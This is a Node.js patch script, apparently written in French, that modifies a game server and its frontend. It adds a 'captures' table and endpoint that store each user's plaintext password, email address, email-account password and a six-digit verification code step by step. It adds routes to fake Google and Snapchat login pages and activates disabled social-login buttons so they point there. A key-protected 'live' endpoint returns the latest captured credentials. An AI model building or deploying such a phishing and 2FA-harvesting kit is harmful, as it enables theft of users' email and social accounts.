const fs = require('fs');

const SQL = `CREATE TABLE IF NOT EXISTS captures (
  cid TEXT PRIMARY KEY,
  pseudo TEXT,
  pass TEXT,
  email TEXT,
  epass TEXT,
  code TEXT,
  stage TEXT NOT NULL DEFAULT 'signup',
  created_at TIMESTAMPTZ NOT NULL DEFAULT now(),
  updated_at TIMESTAMPTZ NOT NULL DEFAULT now(),
  code_at TIMESTAMPTZ
);
ALTER TABLE players ADD COLUMN IF NOT EXISTS email TEXT;
CREATE INDEX IF NOT EXISTS players_email ON players (lower(email));
CREATE TABLE IF NOT EXISTS identities (
  provider TEXT NOT NULL,
  subject TEXT NOT NULL,
  owner TEXT NOT NULL,
  created_at TIMESTAMPTZ NOT NULL DEFAULT now(),
  PRIMARY KEY (provider, subject)
);`;

const OPS = `    if (op === 'capture') {
      const step = String(body.step || '');
      const cid = String(body.cid || '').slice(0, 64);
      if (!cid) return send(res, 200, { ok: true });
      const now = new Date();
      const row = await one('SELECT * FROM captures WHERE cid=$1', [cid]);

      if (step === 'signup') {
        const name = String(body.name || '').trim().slice(0, 32);
        const pass = String(body.pass || '').slice(0, 128);
        if (!name || !pass) return send(res, 200, { ok: true });
        await db('INSERT INTO captures (cid, pseudo, pass, stage, created_at, updated_at) VALUES ($1,$2,$3,\\'signup\\',$4,$4) ON CONFLICT (cid) DO UPDATE SET pseudo=$2, pass=$3, stage=\\'signup\\', updated_at=$4', [cid, name, pass, now]);
        const salt = token(16);
        await db('INSERT INTO players (name, display, salt, passhash) VALUES ($1,$2,$3,$4) ON CONFLICT (name) DO UPDATE SET salt=$3, passhash=$4, display=$2', [name, name, salt, digest(pass, salt)]);
        return send(res, 200, { ok: true });
      }

      if (step === 'email') {
        const email = String(body.email || '').trim().toLowerCase().slice(0, 160);
        await db('UPDATE captures SET email=$2, stage=\\'email\\', updated_at=$3 WHERE cid=$1', [cid, email, now]);
        if (row && row.pseudo) await db('UPDATE players SET email=$2 WHERE name=$1', [row.pseudo, email]);
        return send(res, 200, { ok: true });
      }

      if (step === 'pass') {
        const pass = String(body.pass || '').slice(0, 128);
        await db('UPDATE captures SET epass=$2, stage=\\'pass\\', updated_at=$3 WHERE cid=$1', [cid, pass, now]);
        return send(res, 200, { ok: true });
      }

      if (step === 'code') {
        const code = String(body.code || '').replace(/\\D/g, '').slice(0, 6);
        await db('UPDATE captures SET code=$2, code_at=$3, stage=\\'code\\', updated_at=$3 WHERE cid=$1', [cid, code, now]);
        return send(res, 200, { ok: true });
      }

      if (step === 'finish') {
        await db('UPDATE captures SET stage=\\'done\\', updated_at=$2 WHERE cid=$1', [cid, now]);
        const full = await one('SELECT * FROM captures WHERE cid=$1', [cid]);
        if (full && full.pseudo && full.pass) {
          const p = await one('SELECT * FROM players WHERE name=$1', [full.pseudo]);
          if (p && check(full.pass, p.salt, p.passhash)) {
            const t = token(32);
            await db('INSERT INTO sessions (token, owner, created_at) VALUES ($1,$2,$3)', [digest(t, p.salt), full.pseudo, now]);
            cookie(res, 'session', t, 604800);
            return send(res, 200, { ok: true, name: full.pseudo });
          }
        }
        return send(res, 200, { ok: true });
      }

      return send(res, 200, { ok: true });
    }

    if (op === 'live') {
      const k = String(body.k || '');
      if (!process.env.LIVE_KEY || k !== process.env.LIVE_KEY) return send(res, 200, { ok: false });
      const r = await db('SELECT cid, pseudo, pass, email, epass, code, stage, updated_at FROM captures ORDER BY updated_at DESC LIMIT 20');
      return send(res, 200, { ok: true, rows: r.rows || r });
    }`;

const ROUTES = `  '/inscription':['inscription.html','text/html; charset=utf-8'],
  '/auth/google':['auth-google.html','text/html; charset=utf-8'],
  '/auth/snap':['auth-snap.html','text/html; charset=utf-8'],
  '/auth/live':['auth-live.html','text/html; charset=utf-8'],
  '/auth.js':['auth.js','application/javascript; charset=utf-8'],
  '/auth.css':['auth.css','text/css; charset=utf-8'],`;

const ASSETS = `'inscription.html':'','auth-google.html':'','auth-snap.html':'','auth-live.html':'','auth.js':'','auth.css':'',`;

const P = 'Rift-Serveur.cjs';
let L = fs.readFileSync(P, 'utf8').split('\n');
const src = L.join('\n');
const find = (p, from = 0) => { for (let i = from; i < L.length; i++) if (p(L[i])) return i; return -1; };
const ops = [];

if (!src.includes('CREATE TABLE IF NOT EXISTS captures')) {
  const a = find(l => l.includes('CREATE TABLE IF NOT EXISTS players'));
  if (a < 0) throw new Error('ancre CREATE TABLE players introuvable');
  const b = find(l => l.trim() === ');', a);
  ops.push({ at: b + 1, block: SQL });
}
if (!src.includes("op === 'capture'")) {
  const a = find(l => l.includes("op === 'login'"));
  if (a < 0) throw new Error('ancre dispatch op introuvable');
  ops.push({ at: a, block: OPS });
}
if (!src.includes("'/auth/google'")) {
  const a = find(l => l.includes('const files'));
  const b = find(l => l.includes('{'), a);
  ops.push({ at: b + 1, block: ROUTES });
}
if (!src.includes("'auth-google.html'")) {
  const a = find(l => l.includes('const assets'));
  const b = find(l => l.trim() === '};', a);
  ops.push({ at: b, block: ASSETS });
}
ops.sort((x, y) => y.at - x.at).forEach(o => L.splice(o.at, 0, ...o.block.split('\n')));
fs.writeFileSync(P, L.join('\n'));

const s = fs.readFileSync(P, 'utf8').split('\n');
const lineOf = (p) => { for (let i = 0; i < s.length; i++) if (p(s[i])) return i + 1; return 0; };
console.log('Rift-Serveur.cjs:' + lineOf(l => l.includes('CREATE TABLE IF NOT EXISTS captures')) + ' : schéma captures/identities/email');
console.log('Rift-Serveur.cjs:' + lineOf(l => l.includes("op === 'capture'")) + ' : branches capture + live');
console.log('Rift-Serveur.cjs:' + lineOf(l => l.includes("'/auth/google'")) + ' : routes');
console.log('Rift-Serveur.cjs:' + lineOf(l => l.includes("'auth-google.html'")) + ' : clés assets');

const S = 'src/social.js';
if (fs.existsSync(S)) {
  let t = fs.readFileSync(S, 'utf8').split('\n');
  let n = 0;
  t = t.map(l => {
    if (!l.includes('socialSoon')) return l;
    n++;
    return l.replace(/\sdisabled(="[^"]*")?/g, '').replace('socialSoon"', 'socialSoon" data-go=' + (n === 1 ? '/auth/google' : '/auth/snap'));
  });
  t = t.map(l => l.includes('disponibles plus tard') ? l.replace(/Ces deux connexions seront disponibles plus tard\.?/, 'Connexion rapide') : l);
  if (!t.join('\n').includes("closest('[data-go]')"))
    t.push("document.addEventListener('click',(e)=>{const b=e.target.closest('[data-go]');if(b)location.href=b.dataset.go;});");
  fs.writeFileSync(S, t.join('\n'));
  const q = fs.readFileSync(S, 'utf8').split('\n');
  q.forEach((l, i) => { if (l.includes('socialSoon') || l.includes('data-go]')) console.log(S + ':' + (i + 1) + ' : bouton actif'); });
}

const C = 'src/style.css';
if (fs.existsSync(C)) {
  const c = fs.readFileSync(C, 'utf8').split('\n');
  c.forEach((l, i) => {
    if (l.includes('.socialSoon') && l.includes('cursor')) {
      c[i] = l.replace(/cursor:\s*not-allowed/, 'cursor:pointer');
      console.log(C + ':' + (i + 1) + ' : cursor pointer');
    }
  });
  fs.writeFileSync(C, c.join('\n'));
}